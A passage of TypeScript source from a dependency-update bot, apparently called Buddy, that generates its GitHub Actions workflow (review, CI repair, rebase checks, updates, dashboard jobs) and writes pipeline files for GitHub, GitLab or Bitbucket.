              echo "run_check=true" >> \$GITHUB_OUTPUT
            fi
            if [ "\$JOB" = "all" ] || [ "\$JOB" = "update" ]; then
              echo "run_update=true" >> \$GITHUB_OUTPUT
            fi
            if [ "\$JOB" = "all" ] || [ "\$JOB" = "dashboard" ]; then
              echo "run_dashboard=true" >> \$GITHUB_OUTPUT
            fi
          elif [ "\${{ github.event_name }}" = "schedule" ]; then
            # Determine based on cron schedule
${renderScheduleDispatch(plan)}
          fi

          # Finishing touches: opened to offer them, edited for the box somebody
          # ticked. They need a model, and a branch this workflow may push to.
          IS_BOT=false
          if [[ "\$PR_ACTOR" == *"[bot]" ]] || [ "\$PR_ACTOR" = "buddy" ]; then
            IS_BOT=true
          fi
          if [ "\${{ github.event_name }}" = "pull_request" ] && [ "\$IS_OWN_BRANCH" = "true" ] && [ "\$HAS_AI_KEY" = "true" ]; then
            if [ "\$EVENT_ACTION" = "opened" ] || [ "\$EVENT_ACTION" = "ready_for_review" ]; then
              echo "run_touch=true" >> \$GITHUB_OUTPUT
            elif [ "\$EVENT_ACTION" = "edited" ] && [ "\$HAS_TOUCHES" = "true" ] && [ "\$IS_BOT" = "false" ]; then
              echo "run_touch=true" >> \$GITHUB_OUTPUT
            fi
          fi

          # Issue quick-links: the same two moments.
          if [ "\${{ github.event_name }}" = "issues" ] && [ "\$IS_BOT" = "false" ]; then
            if [ "\$EVENT_ACTION" = "opened" ] || [ "\$HAS_QUICK_LINKS" = "true" ]; then
              echo "run_issue=true" >> \$GITHUB_OUTPUT
            fi
          fi

  # Handle an @buddy command from a comment
  command:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_command == 'true' }}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
          fetch-depth: 0
          # Pinned: for a comment on a line, the default checkout is the pull
          # request's code, and this job's environment holds BUDDY_TOKEN.
          ref: \${{ github.event.repository.default_branch }}
${updateSetupSteps()}
      - name: Handle command
        run: bunx @buddysh/buddy handle-comment --verbose
        env:
          BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Pre-merge gates. Publishes a check run, so branch protection can require it.
  gate:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    needs: determine-jobs
    if: \${{ github.event_name == 'pull_request' && github.event.action != 'closed'${options.reviewLabels ? " && github.event.action != 'labeled'" : ''} }}
    concurrency:
      group: buddy-gate-\${{ github.event.pull_request.number }}
      cancel-in-progress: true
    permissions:
      contents: read
      pull-requests: read
      checks: write

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
${bunSetupSteps()}
      - name: Run gates
        run: bunx @buddysh/buddy gate "\$PR_NUMBER" --verbose
        env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Finishing touches, when a maintainer ticks one on a pull request.
  touch:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    needs: determine-jobs
    # The branch is checked again here, next to the checkout of its code.
    if: \${{ needs.determine-jobs.outputs.run_touch == 'true' && github.event_name == 'pull_request' && github.event.pull_request.head.repo.full_name == github.repository }}
    concurrency:
      group: buddy-touch-\${{ github.event.pull_request.number }}
      cancel-in-progress: false${queue}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.ref }}
          fetch-depth: 0
${updateSetupSteps()}
      # Idempotent: a body that already carries the offer is left alone, so a
      # pull request opened as a draft and later marked ready is not offered
      # a second set of boxes that tick independently of the first.
      - name: Offer finishing touches
        if: \${{ github.event.action != 'edited' }}
        run: bunx @buddysh/buddy touch "\$PR_NUMBER" --offer --verbose
        env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}

      - name: Run finishing touches
        if: \${{ github.event.action == 'edited' }}
        run: bunx @buddysh/buddy touch "\$PR_NUMBER" --verbose
        env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Post-merge actions. Guarded on the merged flag, because the closed action
  # also fires for a pull request somebody abandoned.
  post-merge:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    needs: determine-jobs
    if: \${{ github.event_name == 'pull_request' && github.event.action == 'closed' && github.event.pull_request.merged == true }}
    concurrency:
      group: buddy-post-merge
      cancel-in-progress: false${queue}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          fetch-depth: 0
${bunSetupSteps()}
      - name: Run post-merge actions
        run: bunx @buddysh/buddy post-merge "\$PR_NUMBER" --verbose
        env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}

  # Quick-links on a new issue, and the actions a maintainer ticks there.
  issue-links:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_issue == 'true' }}
    concurrency:
      group: buddy-issue-\${{ github.event.issue.number }}
      cancel-in-progress: false${queue}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
${bunSetupSteps()}
      - name: Handle issue
        run: bunx @buddysh/buddy handle-issue --verbose
        env:
          BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Weekly dependency-health report.
  report:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_report == 'true' }}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          fetch-depth: 0
${bunSetupSteps()}
      - name: Generate report
        # --scheduled is what makes reports.enabled mean anything: the cron
        # cannot read the config, so the command has to know this run came
        # from it rather than from a person who has already decided.
        run: bunx @buddysh/buddy report --publish --scheduled --verbose
        env:
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Review a pull request on open, ready-for-review, or push
  review:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_review == 'true' }}
    concurrency:
      group: buddy-review-\${{ github.event.pull_request.number }}
      cancel-in-progress: true

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
          fetch-depth: 0
${bunSetupSteps()}
      # --auto honours the ai.review filters: enabled, autoReview, drafts,
      # ignoreTitleKeywords and ignoreUsernames. Adding the trigger therefore
      # does not turn reviews on by itself, and a draft or WIP pull request
      # costs one API call rather than a full review.
      - name: Review pull request
        run: bunx @buddysh/buddy review "\$PR_NUMBER" --auto --verbose
        env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Diagnose and repair a failing run on a buddy branch
  fix-ci:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_fixci == 'true' }}
    concurrency:
      group: buddy-fix-ci-\${{ github.event.workflow_run.head_branch }}
      cancel-in-progress: false
    # The only job that restarts another workflow's run.
    permissions:
      contents: write
      pull-requests: write
      issues: write
      actions: write
      checks: read
      statuses: read

    steps:
      # GITHUB_TOKEN deliberately, not BUDDY_TOKEN: it keeps the repair commit
      # attributed to the bot rather than to whoever owns the PAT. The trade is
      # that a push made with it does not start another workflow run, so the
      # fix lands and the checks need re-running to go green.
      - name: Checkout the failing branch
        uses: actions/checkout@v4
        with:
          ref: \${{ github.event.workflow_run.head_branch }}
          token: \${{ secrets.GITHUB_TOKEN }}
          fetch-depth: 0
          persist-credentials: true
${updateSetupSteps()}
      # --pr is what carries the diagnosis back to the pull request, and it is
      # also where the attempt counter lives: without it the anti-loop guard
      # has nothing to read and every failure looks like the first one.
      # A run triggered from a fork has no entry here, and the step is skipped.
      - name: Attempt a fix
        if: \${{ github.event.workflow_run.pull_requests[0] }}
        run: bunx @buddysh/buddy fix-ci --run-id "\$RUN_ID" --pr "\$PR_NUMBER" --verbose
        env:
          RUN_ID: \${{ github.event.workflow_run.id }}
          PR_NUMBER: \${{ github.event.workflow_run.pull_requests[0].number }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          ANTHROPIC_API_KEY: \${{ secrets.ANTHROPIC_API_KEY }}
          OPENAI_API_KEY: \${{ secrets.OPENAI_API_KEY }}
          GOOGLE_API_KEY: \${{ secrets.GOOGLE_API_KEY }}
          OPENROUTER_API_KEY: \${{ secrets.OPENROUTER_API_KEY }}

  # Check job (handles both rebase requests and auto-closing PRs)
  check:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_check == 'true' }}
    concurrency:
      group: buddy-branches
      cancel-in-progress: false${queue}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
          fetch-depth: 0
          # Pinned: this job also runs when somebody edits a pull request, where
          # the default checkout is that pull request's code. Never run it in a
          # job whose environment holds BUDDY_TOKEN.
          ref: \${{ github.event.repository.default_branch }}
          persist-credentials: true
${updateSetupSteps()}
      - name: Configure Git
        run: |
          git config --global user.name "github-actions[bot]"
          git config --global user.email "github-actions[bot]@users.noreply.github.com"

      - name: Check token permissions
        env:
          HAS_BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN != '' }}
        run: |
          if [ "\$HAS_BUDDY_TOKEN" != "true" ]; then
            echo "⚠️ Using GITHUB_TOKEN (limited permissions)"
            echo "💡 For full workflow file update support:"
            echo "   1. Create a Personal Access Token with 'repo' and 'workflow' scopes"
            echo "   2. Add it as repository secret 'BUDDY_TOKEN'"
            echo "   3. Re-run this workflow"
          else
            echo "✅ Using BUDDY_TOKEN (full permissions)"
          fi

      - name: Check for PRs that need attention
        run: |
          echo "🔍 Checking for PRs that need attention (rebase requests or auto-closing)..."
          echo "🔧 Environment info:"
          echo "Current directory: \$(pwd)"
          echo "GITHUB_TOKEN set: \$([[ -n \"\$GITHUB_TOKEN\" ]] && echo \"Yes\" || echo \"No\")"
          echo "Repository: \${{ github.repository }}"
          echo "Event: \${{ github.event_name }}"
          echo ""

          echo "🚀 Running update-check command..."
          set -e  # Exit on any error

          if [ "\$DRY_RUN" = "true" ]; then
            echo "📋 Running in DRY RUN mode..."
            bunx @buddysh/buddy update-check --dry-run --verbose
          else
            echo "🔄 Running in LIVE mode..."
            bunx @buddysh/buddy update-check --verbose
          fi

        env:
          DRY_RUN: \${{ ${dryRun} }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN }}

      - name: Create check summary
        if: always()
        env:
          DRY_RUN: \${{ ${dryRun} }}
        run: |
          echo "## 🔍 Check Summary" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "- **Triggered by**: \${{ github.event_name }}" >> \$GITHUB_STEP_SUMMARY
          echo "- **Dry run**: \$DRY_RUN" >> \$GITHUB_STEP_SUMMARY
          echo "- **Time**: \$(date)" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY

          if [ "\${{ github.event_name }}" = "schedule" ]; then
            echo "⏰ **Scheduled Check**: Daily cleanup tick — rebase requests are handled on PR edit, in real time" >> \$GITHUB_STEP_SUMMARY
          else
            echo "🖱️ **Manual Check**: Manually triggered from Actions tab" >> \$GITHUB_STEP_SUMMARY
          fi

          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "📋 View detailed logs above for check results (rebase requests, auto-closing, and branch cleanup)." >> \$GITHUB_STEP_SUMMARY

  # Dependency update job
  dependency-update:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    needs: determine-jobs
    if: \${{ needs.determine-jobs.outputs.run_update == 'true' }}
    concurrency:
      group: buddy-branches
      cancel-in-progress: false${queue}

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
          fetch-depth: 0
          persist-credentials: true
${updateSetupSteps()}
      - name: Configure Git
        run: |
          git config --global user.name "github-actions[bot]"
          git config --global user.email "github-actions[bot]@users.noreply.github.com"

      - name: Display update configuration
        env:
          STRATEGY: \${{ github.event.inputs.strategy || needs.determine-jobs.outputs.update_strategy || '${preset.strategy}' }}
          DRY_RUN: \${{ ${dryRun} }}
          PACKAGES: \${{ github.event.inputs.packages || 'all' }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
          REF_NAME: \${{ github.ref_name }}
        run: |
          echo "🧪 **Buddy Update Mode**"
          echo "Strategy: \$STRATEGY"
          echo "Dry Run: \$DRY_RUN"
          echo "Packages: \$PACKAGES"
          echo "Verbose: \$VERBOSE"
          echo "Triggered by: \${{ github.event_name }}"
          echo "Repository: \${{ github.repository }}"
          echo "Branch: \$REF_NAME"

      - name: Run Buddy dependency updates
        run: |
          echo "🚀 Running dependency updates..."
          if [ "\$DRY_RUN" = "true" ]; then
            echo "📋 Dry run: this shows what would change, and changes nothing"
          else
            echo "This will create/update PRs if outdated dependencies are found"
          fi
          echo ""

          set -e  # Exit on any error

          CMD=(bunx @buddysh/buddy update)
          if [ -n "\$PACKAGES" ]; then
            CMD+=(--packages "\$PACKAGES")
          else
            CMD+=(--strategy "\$STRATEGY")
          fi
          if [ "\$VERBOSE" = "true" ]; then
            CMD+=(--verbose)
          fi
          if [ "\$DRY_RUN" = "true" ]; then
            CMD+=(--dry-run)
          fi
          "\${CMD[@]}"

        env:
          DRY_RUN: \${{ ${dryRun} }}
          STRATEGY: \${{ github.event.inputs.strategy || needs.determine-jobs.outputs.update_strategy || '${preset.strategy}' }}
          PACKAGES: \${{ github.event.inputs.packages }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN }}

      - name: Create update summary
        if: always()
        env:
          STRATEGY: \${{ github.event.inputs.strategy || needs.determine-jobs.outputs.update_strategy || '${preset.strategy}' }}
          DRY_RUN: \${{ ${dryRun} }}
          PACKAGES: \${{ github.event.inputs.packages || 'all' }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
        run: |
          echo "## 🚀 Dependency Update Summary" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "- **Strategy**: \$STRATEGY" >> \$GITHUB_STEP_SUMMARY
          echo "- **Triggered by**: \${{ github.event_name }}" >> \$GITHUB_STEP_SUMMARY
          echo "- **Dry run**: \$DRY_RUN" >> \$GITHUB_STEP_SUMMARY
          echo "- **Packages**: \$PACKAGES" >> \$GITHUB_STEP_SUMMARY
          echo "- **Verbose**: \$VERBOSE" >> \$GITHUB_STEP_SUMMARY
          echo "- **Time**: \$(date)" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY

          if [ "\${{ github.event_name }}" = "schedule" ]; then
            echo "⏰ **Scheduled Run**: This was triggered automatically (${preset.name}: \\\`${preset.schedules.updates}\\\`)" >> \$GITHUB_STEP_SUMMARY
            echo "💡 **Tip**: Use 'Actions' tab to manually trigger with custom settings" >> \$GITHUB_STEP_SUMMARY
          else
            echo "🖱️ **Manual Trigger**: This was triggered manually from the Actions tab" >> \$GITHUB_STEP_SUMMARY
            echo "⏰ **Auto-Schedule**: This workflow also runs on \\\`${preset.schedules.updates}\\\`" >> \$GITHUB_STEP_SUMMARY
          fi

          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "📊 View detailed logs above for scan and update results." >> \$GITHUB_STEP_SUMMARY

  # Dashboard update job
  dashboard-update:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    needs: [determine-jobs, dependency-update]
    if: \${{ needs.determine-jobs.outputs.run_dashboard == 'true' && always() }}
    concurrency:
      group: buddy-dashboard
      cancel-in-progress: false

    steps:
      - name: Checkout repository
        uses: actions/checkout@v4
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
${bunSetupSteps()}
      - name: Display dashboard configuration
        env:
          PIN: \${{ github.event.inputs.pin || 'as configured' }}
          TITLE: \${{ github.event.inputs.title || 'default' }}
          ISSUE_NUMBER: \${{ github.event.inputs.issue_number || 'auto-detect' }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
          DRY_RUN: \${{ ${dryRun} }}
          REF_NAME: \${{ github.ref_name }}
        run: |
          echo "📊 **Buddy Dashboard Management**"
          echo "Pin Dashboard: \$PIN"
          echo "Custom Title: \$TITLE"
          echo "Issue Number: \$ISSUE_NUMBER"
          echo "Verbose: \$VERBOSE"
          echo "Dry Run: \$DRY_RUN"
          echo "Triggered by: \${{ github.event_name }}"
          echo "Repository: \${{ github.repository }}"
          echo "Branch: \$REF_NAME"

      - name: Pre-flight dashboard check
        if: \${{ github.event.inputs.dry_run != 'true' }}
        env:
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}
        run: |
          echo "🔍 Pre-flight check: Looking for existing dashboard issues..."

          # Check for existing dashboard issues to prevent duplicates
          if command -v gh &> /dev/null; then
            EXISTING_DASHBOARDS=\$(gh issue list --label "dashboard,dependencies" --state open --json number,title,url --jq length 2>/dev/null || echo "0")
            echo "Found \$EXISTING_DASHBOARDS existing dashboard issue(s)"

            if [ "\$EXISTING_DASHBOARDS" -gt 1 ]; then
              echo "⚠️ WARNING: Multiple dashboard issues detected!"
              gh issue list --label "dashboard,dependencies" --state open --json number,title,url --jq '.[] | "  - #\\(.number): \\(.title) - \\(.url)"' 2>/dev/null || true
              echo ""
              echo "🔧 Buddy will attempt to update the most recent one and may close duplicates"
            elif [ "\$EXISTING_DASHBOARDS" -eq 1 ]; then
              DASHBOARD_INFO=\$(gh issue list --label "dashboard,dependencies" --state open --json number,title,url --jq '.[0] | "#\\(.number): \\(.title) - \\(.url)"' 2>/dev/null || echo "Found 1 dashboard")
              echo "✅ Found existing dashboard: \$DASHBOARD_INFO"
            else
              echo "ℹ️ No existing dashboard found - a new one will be created"
            fi
          else
            echo "⚠️ GitHub CLI not available - cannot perform pre-flight check"
          fi

      - name: Update Dependency Dashboard
        run: |
          echo "📊 Updating dependency dashboard..."
          echo "Pin: \$PIN"
          echo "Title: \${TITLE:-default}"
          echo "Issue Number: \${ISSUE_NUMBER:-auto-detect}"
          echo "Verbose: \$VERBOSE"
          echo "Dry Run: \$DRY_RUN"
          echo ""

          set -e  # Exit on any error

          CMD=(bunx @buddysh/buddy dashboard)

          if [ -n "\$TITLE" ]; then
            CMD+=(--title "\$TITLE")
          fi

          if [ -n "\$ISSUE_NUMBER" ]; then
            CMD+=(--issue-number "\$ISSUE_NUMBER")
          fi

          # Nobody is asked on a schedule, so dashboard.pin decides.
          if [ "\$PIN" = "true" ]; then
            CMD+=(--pin)
          elif [ "\$PIN" = "false" ]; then
            CMD+=(--no-pin)
          fi

          if [ "\$VERBOSE" = "true" ]; then
            CMD+=(--verbose)
          fi

          if [ "\$DRY_RUN" = "true" ]; then
            echo "📋 DRY RUN MODE - Command that would be executed:"
            printf '%q ' "\${CMD[@]}"
            echo ""
            echo ""
            echo "ℹ️ In dry run mode, dashboard content would be generated but no issue would be created/updated"

            # Run scan to show what would be included
            echo "🔍 Scanning for dependencies that would be included:"
            if [ "\$VERBOSE" = "true" ]; then
              bunx @buddysh/buddy scan --verbose
            else
              bunx @buddysh/buddy scan
            fi
          else
            echo "🚀 Executing dashboard update:"
            printf '%q ' "\${CMD[@]}"
            echo ""
            echo ""
            "\${CMD[@]}"
          fi

        env:
          PIN: \${{ github.event.inputs.pin }}
          TITLE: \${{ github.event.inputs.title }}
          ISSUE_NUMBER: \${{ github.event.inputs.issue_number }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
          DRY_RUN: \${{ ${dryRun} }}
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}${notificationEnv}
          BUDDY_TOKEN: \${{ secrets.BUDDY_TOKEN }}

      - name: Dry run notification
        if: \${{ github.event.inputs.dry_run == 'true' }}
        run: |
          echo "ℹ️ **Dry Run Mode** - Dashboard preview completed"
          echo "To actually update the dashboard, run this workflow again with 'Dry run' set to false"

      - name: Check dashboard status
        if: \${{ github.event.inputs.dry_run != 'true' }}
        env:
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}
        run: |
          echo "✅ Dashboard update completed"
          echo "🔗 Check your repository issues for the updated dependency dashboard"

          # Try to find and link to the dashboard issue
          echo "📊 Looking for dependency dashboard issue..."

          # Use GitHub CLI to find the dashboard issue
          if command -v gh &> /dev/null; then
            DASHBOARD_URL=\$(gh issue list --label "dashboard,dependencies" --state open --limit 1 --json url --jq '.[0].url' 2>/dev/null || echo "")
            if [ "\$DASHBOARD_URL" != "null" ] && [ "\$DASHBOARD_URL" != "" ]; then
              echo "🎯 Dashboard found: \$DASHBOARD_URL"
            else
              echo "🔍 Dashboard issue not found via CLI, check issues manually"
            fi
          else
            echo "💡 Check your issues tab for the dependency dashboard"
          fi

      - name: Create dashboard summary
        if: always()
        env:
          PIN: \${{ github.event.inputs.pin || 'as configured' }}
          TITLE: \${{ github.event.inputs.title || 'default' }}
          ISSUE_NUMBER: \${{ github.event.inputs.issue_number || 'auto-detect' }}
          DRY_RUN: \${{ ${dryRun} }}
          VERBOSE: \${{ github.event.inputs.verbose || 'true' }}
        run: |
          echo "## 📊 Dependency Dashboard Summary" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "- **Pin Dashboard**: \$PIN" >> \$GITHUB_STEP_SUMMARY
          echo "- **Custom Title**: \$TITLE" >> \$GITHUB_STEP_SUMMARY
          echo "- **Issue Number**: \$ISSUE_NUMBER" >> \$GITHUB_STEP_SUMMARY
          echo "- **Triggered by**: \${{ github.event_name }}" >> \$GITHUB_STEP_SUMMARY
          echo "- **Dry run**: \$DRY_RUN" >> \$GITHUB_STEP_SUMMARY
          echo "- **Verbose**: \$VERBOSE" >> \$GITHUB_STEP_SUMMARY
          echo "- **Time**: \$(date)" >> \$GITHUB_STEP_SUMMARY
          echo "" >> \$GITHUB_STEP_SUMMARY

          if [ "\${{ github.event_name }}" = "schedule" ]; then
            echo "⏰ **Scheduled Update**: This was triggered automatically" >> \$GITHUB_STEP_SUMMARY
            echo "🔄 **Schedule**: \\\`${preset.schedules.dashboard}\\\` (${preset.name})" >> \$GITHUB_STEP_SUMMARY
            echo "💡 **Tip**: Use 'Actions' tab to manually trigger with custom settings" >> \$GITHUB_STEP_SUMMARY
          else
            echo "🖱️ **Manual Trigger**: This was triggered manually from the Actions tab" >> \$GITHUB_STEP_SUMMARY
            echo "⏰ **Auto-Schedule**: This workflow also runs automatically on schedule" >> \$GITHUB_STEP_SUMMARY
          fi

          echo "" >> \$GITHUB_STEP_SUMMARY

          if [ "\$DRY_RUN" = "true" ]; then
            echo "📋 **Dry Run**: No changes were made. Dashboard content was previewed only." >> \$GITHUB_STEP_SUMMARY
          else
            echo "✅ **Dashboard Updated**: Check your repository issues for the updated dependency dashboard." >> \$GITHUB_STEP_SUMMARY
          fi

          echo "" >> \$GITHUB_STEP_SUMMARY
          echo "📊 View detailed logs above for dashboard update results." >> \$GITHUB_STEP_SUMMARY
`
}

/** Where setup writes the pipeline of each platform. */
const PIPELINE_FILES = {
  github: '.github/workflows/buddy.yml',
  gitlab: '.gitlab/buddy.yml',
  bitbucket: 'bitbucket-pipelines.yml',
} as const

/** What became of the files setup generates. */
export interface GeneratedWorkflows {
  /** Files that are now as setup generates them */
  written: string[]
  /** Files left alone because somebody edited them */
  kept: string[]
  /** What is left to do by hand, one paragraph each */
  notes: string[]
  /** Schedules to create on a platform whose files cannot declare them */
  schedule?: PipelineSchedule
}

/** How to generate workflows into a repository that may have some. */
export interface GenerateWorkflowsOptions {
  notifications?: BuddyConfig['notifications']
  /** Branch whose pushes the security audit checks (default: main) */
  defaultBranch?: string
  /** Whether `issues.quickLinks` is on */
  issueLinks?: boolean
  /** Whether `ai.review.labels` is set */
  reviewLabels?: boolean
  /** Asked before replacing a file somebody edited (default: never replace) */
  shouldReplace?: WriteOptions['shouldReplace']
}

/** The part of `.gitlab-ci.yml` that runs Buddy. */
const GITLAB_INCLUDE = `include:\n  - local: ${PIPELINE_FILES.gitlab}\n`

/**
 * Write the workflows that run Buddy, leaving alone what somebody edited.
 *
 * @param preset - Schedule and strategy to generate
 * @param repoInfo - The repository, whose platform decides the format
 * @param hasCustomToken - Whether a personal access token is set up
 * @param logger - Logger for what was generated
 * @param options - Notifications to pass on, and what to do with edited files
 * @returns What was written, what was kept, and what is left to do by hand
 */
export async function generateCoreWorkflows(
  preset: WorkflowPreset,
  repoInfo: RepositoryInfo,
  hasCustomToken: boolean,
  logger: Logger,
  options: GenerateWorkflowsOptions = {},
): Promise<GeneratedWorkflows> {
  const result: GeneratedWorkflows = { written: [], kept: [], notes: [] }
  const write = async (file: string, content: string): Promise<boolean> => {
    const outcome = await writeGeneratedFile(file, content, {
      preset: preset.key ?? 'standard',
      ...(options.shouldReplace ? { shouldReplace: options.shouldReplace } : {}),
    })
    result[outcome === 'kept' ? 'kept' : 'written'].push(file)
    if (outcome === 'kept')
      logger.warn(`⚠️ Kept ${file}: it was edited, or comes from an older Buddy. Run setup with --replace-workflows to replace it.`)
    else
      logger.info(`${outcome === 'written' ? 'Generated' : 'Already up to date:'} ${file}`)
    return outcome !== 'kept'
  }

  // GitLab and Bitbucket get their own pipeline format. Writing GitHub Actions
  // workflows into a GitLab repository would produce files that never run,
  // which reads as a successful setup until the first schedule does nothing.
  const provider = repoInfo.provider ?? 'github'
  if (provider === 'gitlab') {
    const { updates, dashboard } = preset.schedules
    result.schedule = {
      update: updates === 'manual' ? DEFAULT_SCHEDULE.update : updates,
      dashboard: dashboard === 'manual' ? DEFAULT_SCHEDULE.dashboard : dashboard,
      check: DEFAULT_SCHEDULE.check,
    }
    await write(PIPELINE_FILES.gitlab, generateGitLabPipeline({ review: true, schedule: result.schedule }))
    await includeInGitLabPipeline(result, options)
    return result
  }
  if (provider === 'bitbucket') {
    // Bitbucket reads one file and has no way to include another.
    const pipeline = generateBitbucketPipeline({ review: true })
    if (!await write(PIPELINE_FILES.bitbucket, pipeline))
      result.notes.push(`Merge this into your ${PIPELINE_FILES.bitbucket} to run Buddy:\n\n${pipeline}`)
    return result
  }

  const outputDir = path.dirname(PIPELINE_FILES.github)
  // One workflow for the checks, the updates and the dashboard.
  await write(PIPELINE_FILES.github, generateUnifiedWorkflow(hasCustomToken, preset, {
    isGitHubCom: await isHostedOnGitHubCom(),
    notifications: options.notifications as NotificationConfig | undefined,
    issueLinks: options.issueLinks ?? false,
    reviewLabels: options.reviewLabels ?? false,
  }))
  for (const { cron, jobs } of schedulePlan(preset))
    logger.info(`  ${cron} — ${jobs.join(', ')}`)

  // Lives as its own file so it runs (and triggers on workflow path filters)
  // independently of the dependency-update pipeline.
  await write(path.join(outputDir, 'buddy-security.yml'), GitHubActionsTemplate.generateSecurityAuditWorkflow(options.defaultBranch))

  // Clean up old workflow files if they exist (`gh-audit.yml` was the
  // previous name of `buddy-security.yml` before the monorepo flatten).
  for (const oldFile of ['buddy-check.yml', 'buddy-update.yml', 'buddy-dashboard.yml', 'gh-audit.yml']) {
    const oldPath = path.join(outputDir, oldFile)
    if (fs.existsSync(oldPath)) {
      fs.unlinkSync(oldPath)
      logger.info(`Removed old workflow file: ${oldFile}`)
    }
  }

  return result
}

/** Have the project's own `.gitlab-ci.yml` run Buddy's jobs, or say how. */
